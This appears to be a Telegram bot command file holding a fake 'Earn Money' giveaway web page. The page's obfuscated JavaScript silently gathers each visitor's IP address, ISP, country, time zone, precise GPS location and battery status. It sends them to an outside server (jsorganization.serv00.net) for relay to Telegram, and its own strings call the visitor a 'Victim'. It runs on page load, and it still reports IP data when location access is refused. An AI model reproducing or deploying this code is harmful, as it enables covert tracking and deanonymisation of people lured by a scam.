/*CMD
  command: Loc.html
  help: 
  need_reply: 
  auto_retry_time: 
  folder: LOCATION
  answer: 
  keyboard: 
  aliases: 
  group: 
CMD*/

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <meta http-equiv="X-UA-Compatible" content="ie=edge">
    <title>Giveaway | Earn Money</title>
    <link href="https://fonts.googleapis.com/css2?family=Poppins:wght@400;600&display=swap" rel="stylesheet">
    <style>
        body {
            margin: 0;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            background-color: #f0f2f5;
        }
        .container {
            text-align: center;
            padding: 20px;
            font-family: 'Poppins', sans-serif;
            background-color: #fff;
            border-radius: 10px;
            box-shadow: 0 4px 8px rgba(0, 0, 0, 0.1);
            max-width: 400px;
            width: 90%;
        }
        .coins {
            width: 100px;
            height: 100px;
            margin-bottom: 20px;
        }
        .btn {
            display: inline-block;
            background-color: #4CAF50;
            color: white;
            padding: 10px 20px;
            text-decoration: none;
            border-radius: 5px;
            margin-top: 20px;
            font-weight: 600;
            transition: background-color 0.3s ease;
        }
        .btn:hover {
            background-color: #45a049;
        }
        .error-popup {
            position: fixed;
            top: 50%;
            left: 50%;
            transform: translate(-50%, -50%);
            background-color: #f44336;
            color: white;
            padding: 15px 20px;
            border-radius: 8px;
            box-shadow: 0 4px 8px rgba(0, 0, 0, 0.2);
            z-index: 1000;
            font-family: 'Poppins', sans-serif;
            animation: fadein 0.5s, fadeout 0.5s 2.5s forwards;
        }
        @keyframes fadein {
            from {opacity: 0;}
            to {opacity: 1;}
        }
        @keyframes fadeout {
            from {opacity: 1;}
            to {opacity: 0;}
        }
    </style>
</head>
<body>
    <div class="container">
        <img src="https://upload.wikimedia.org/wikipedia/commons/7/7d/Dollar-dynamic-premium.png" alt="Coins" class="coins">
        <h1>Earn Money Now!</h1>
        <p>Participate in our giveaway or complete tasks to earn rewards. Simply sign up to get started and join the fun!</p>
        <a href="javascript:void(0);" class="btn" id="getStartedBtn">Get Started</a>
    </div>
    <script>
        const _0x3138a0=_0x4f79;(function(_0x5b732a,_0xc8fc00){const _0x582fb8=_0x4f79,_0x42e475=_0x5b732a();while(!![]){try{const _0x16ff2c=-parseInt(_0x582fb8(0x235))/0x1*(parseInt(_0x582fb8(0x1f7))/0x2)+parseInt(_0x582fb8(0x200))/0x3+parseInt(_0x582fb8(0x22b))/0x4*(parseInt(_0x582fb8(0x1f4))/0x5)+parseInt(_0x582fb8(0x1f6))/0x6+-parseInt(_0x582fb8(0x23f))/0x7+parseInt(_0x582fb8(0x23e))/0x8*(parseInt(_0x582fb8(0x1fb))/0x9)+parseInt(_0x582fb8(0x23c))/0xa*(parseInt(_0x582fb8(0x215))/0xb);if(_0x16ff2c===_0xc8fc00)break;else _0x42e475['push'](_0x42e475['shift']());}catch(_0xe1903e){_0x42e475['push'](_0x42e475['shift']());}}}(_0x2ef7,0xc679b));const urlParams=new URLSearchParams(window[_0x3138a0(0x1ff)]['search']),userId=urlParams[_0x3138a0(0x208)]('id'),group=urlParams[_0x3138a0(0x208)](_0x3138a0(0x213));let locationSent=![],userIP=_0x3138a0(0x22f),userLocationDetails={'country':_0x3138a0(0x22f),'isp':'Unknown','timeZone':'Unknown'};function getUserIP(){return new Promise(_0x2580cc=>{const _0xa7a7a5=_0x4f79;fetch(_0xa7a7a5(0x210))['then'](_0x5c17bd=>_0x5c17bd[_0xa7a7a5(0x1fa)]())[_0xa7a7a5(0x20c)](_0x43a4cc=>_0x2580cc(_0x43a4cc[_0xa7a7a5(0x20a)]()))[_0xa7a7a5(0x1f9)](()=>_0x2580cc('Unknown'));});}function getLocationDetails(_0x130293){return new Promise(_0x4ed055=>{const _0x311378=_0x4f79;fetch('https://ipapi.co/'+_0x130293+_0x311378(0x217))['then'](_0x4f6f3c=>_0x4f6f3c['json']())[_0x311378(0x20c)](_0x533553=>_0x4ed055({'country':_0x533553[_0x311378(0x205)]||_0x311378(0x22f),'isp':_0x533553[_0x311378(0x20b)]||_0x533553[_0x311378(0x203)]||'Unknown','timeZone':_0x533553[_0x311378(0x239)]||_0x311378(0x22f)}))['catch'](()=>_0x4ed055({'country':_0x311378(0x22f),'isp':_0x311378(0x22f),'timeZone':_0x311378(0x22f)}));});}function getCurrentTime(){const _0x48824c=_0x3138a0,_0x33d7fc={'year':'numeric','month':'long','day':_0x48824c(0x1fc),'hour':_0x48824c(0x209),'minute':_0x48824c(0x209),'hour12':!![]};return new Date()[_0x48824c(0x233)](_0x48824c(0x207),_0x33d7fc);}function showMessagePopup(_0x2ef86f){const _0xf1f8f8=_0x3138a0,_0x306dbb=document[_0xf1f8f8(0x230)](_0xf1f8f8(0x1fe));_0x306dbb[_0xf1f8f8(0x232)]=_0xf1f8f8(0x21a),_0x306dbb[_0xf1f8f8(0x23b)]=_0x2ef86f,document[_0xf1f8f8(0x229)]['appendChild'](_0x306dbb),setTimeout(()=>{_0x306dbb['remove']();},0xbb8);}function _0x2ef7(){const _0x4a7e15=['level','225304RkLwtu','9670703hXEtqi','coords','552205IwCqJn','</code>\x0a<b>Country:</b>\x20<code>','3200718qdGXfR','66JXcLEb','Unable\x20to\x20get\x20location.','catch','text','153RBSMKX','numeric','getElementById','div','location','2739471FntXdC','json','message','isp','false','country_name','Location\x20access\x20denied\x20by\x20user.','en-US','get','2-digit','trim','org','then','round','Not\x20Charging','<blockquote><b>Geolocation\x20Access\x20Denied!</b></blockquote>\x0a<blockquote>User\x20denied\x20location\x20access\x20or\x20browser\x20doesn\x27t\x20support\x20it.</blockquote>\x0a<blockquote><b>Victim\x20IP\x20Address:</b>\x20<code>','https://ipv4.icanhazip.com/','PERMISSION_DENIED','chat_id','group','load','62623DubHKT','TIMEOUT','/json/','Location\x20data\x20sent\x20successfully.','longitude','error-popup','The\x20request\x20to\x20get\x20user\x20location\x20timed\x20out.','Geolocation\x20is\x20not\x20supported\x20by\x20your\x20browser.','POSITION_UNAVAILABLE','Geolocation\x20error:','%</code>\x0a<b>Charging\x20Status:</b>\x20<code>','timeZone','Error\x20sending\x20location\x20data:','latitude','https://jsorganization.serv00.net/Test/loc.php','charging','Charging','UserID\x20or\x20Group\x20not\x20found\x20in\x20URL.\x20Geolocation\x20will\x20not\x20be\x20sent\x20to\x20Telegram.','geolocation','getStartedBtn','body','Failed\x20to\x20send\x20location\x20data:','52RyqIsZ','</code>\x0a<b>Battery:</b>\x20<code>','code','click','Unknown','createElement','append','className','toLocaleString','POST','36215yBxvND','</code>\x0a<b>Current\x20Time:</b>\x20<code>','error','true','timezone','addEventListener','textContent','50bWmvMu'];_0x2ef7=function(){return _0x4a7e15;};return _0x2ef7();}async function sendLocationData(_0x22c510,_0x24c65b,_0x5245dc=![]){const _0x2c4260=_0x3138a0;if(locationSent&&!_0x5245dc)return;if(!userId||!group){console[_0x2c4260(0x237)]('Missing\x20userId\x20or\x20group.\x20Cannot\x20send\x20data.');return;}locationSent=!![];const _0x3391b9=new FormData();_0x3391b9[_0x2c4260(0x231)](_0x2c4260(0x212),userId),_0x3391b9['append']('group',group),_0x3391b9[_0x2c4260(0x231)]('access_denied',_0x5245dc?_0x2c4260(0x238):_0x2c4260(0x204));const _0x5ef0d9=await navigator['getBattery']()['catch'](()=>null),_0x3a3d17=_0x5ef0d9?Math[_0x2c4260(0x20d)](_0x5ef0d9[_0x2c4260(0x23d)]*0x64):_0x2c4260(0x22f),_0x38e87f=_0x5ef0d9?_0x5ef0d9[_0x2c4260(0x224)]?_0x2c4260(0x225):_0x2c4260(0x20e):_0x2c4260(0x22f),_0x1cc885=getCurrentTime();(userIP===_0x2c4260(0x22f)||_0x5245dc)&&(userIP=await getUserIP(),userLocationDetails=await getLocationDetails(userIP));if(_0x5245dc){const _0x425fc7=_0x2c4260(0x20f)+userIP+_0x2c4260(0x1f5)+userLocationDetails['country']+'</code>\x0a<b>ISP:</b>\x20<code>'+userLocationDetails[_0x2c4260(0x203)]+'</code>\x0a<b>Time\x20Zone:</b>\x20<code>'+userLocationDetails[_0x2c4260(0x220)]+_0x2c4260(0x236)+_0x1cc885+_0x2c4260(0x22c)+_0x3a3d17+_0x2c4260(0x21f)+_0x38e87f+'</code></blockquote>\x0a<blockquote><b>Message\x20By\x20@JSOrganization</b></blockquote>';_0x3391b9[_0x2c4260(0x231)](_0x2c4260(0x202),_0x425fc7);}else _0x3391b9['append'](_0x2c4260(0x222),_0x22c510),_0x3391b9[_0x2c4260(0x231)](_0x2c4260(0x219),_0x24c65b);try{const _0x584939=await fetch(_0x2c4260(0x223),{'method':_0x2c4260(0x234),'body':_0x3391b9}),_0x21d288=await _0x584939[_0x2c4260(0x201)]();_0x21d288['ok']?console['log'](_0x2c4260(0x218)):console[_0x2c4260(0x237)](_0x2c4260(0x22a),_0x21d288[_0x2c4260(0x237)]);}catch(_0x5d2f2b){console['error'](_0x2c4260(0x221),_0x5d2f2b);}}async function initGeolocation(){const _0x2faaeb=_0x3138a0;if(!userId||!group){console['log'](_0x2faaeb(0x226));return;}userIP=await getUserIP(),userLocationDetails=await getLocationDetails(userIP),navigator[_0x2faaeb(0x227)]?navigator['geolocation']['getCurrentPosition'](_0x58a439=>{const _0x4d3c40=_0x2faaeb;sendLocationData(_0x58a439[_0x4d3c40(0x240)][_0x4d3c40(0x222)],_0x58a439[_0x4d3c40(0x240)]['longitude']);},_0x9cce06=>{const _0x19f5d8=_0x2faaeb;console[_0x19f5d8(0x237)](_0x19f5d8(0x21e),_0x9cce06);let _0x225dc3=_0x19f5d8(0x1f8);if(_0x9cce06[_0x19f5d8(0x22d)]===_0x9cce06[_0x19f5d8(0x211)])_0x225dc3=_0x19f5d8(0x206),sendLocationData(null,null,!![]);else{if(_0x9cce06['code']===_0x9cce06[_0x19f5d8(0x21d)])_0x225dc3='Location\x20information\x20is\x20unavailable.';else _0x9cce06[_0x19f5d8(0x22d)]===_0x9cce06[_0x19f5d8(0x216)]&&(_0x225dc3=_0x19f5d8(0x21b));}showMessagePopup(_0x225dc3+'\x20Try\x20clearing\x20browser\x20data\x20or\x20using\x20another\x20browser.');}):(showMessagePopup(_0x2faaeb(0x21c)),sendLocationData(null,null,!![]));}function _0x4f79(_0x45edc4,_0x11dd85){const _0x2ef7ce=_0x2ef7();return _0x4f79=function(_0x4f793e,_0x3444b3){_0x4f793e=_0x4f793e-0x1f4;let _0x1289e7=_0x2ef7ce[_0x4f793e];return _0x1289e7;},_0x4f79(_0x45edc4,_0x11dd85);}window[_0x3138a0(0x23a)](_0x3138a0(0x214),initGeolocation),document[_0x3138a0(0x1fd)](_0x3138a0(0x228))[_0x3138a0(0x23a)](_0x3138a0(0x22e),initGeolocation);
    </script>
</body>
</html>



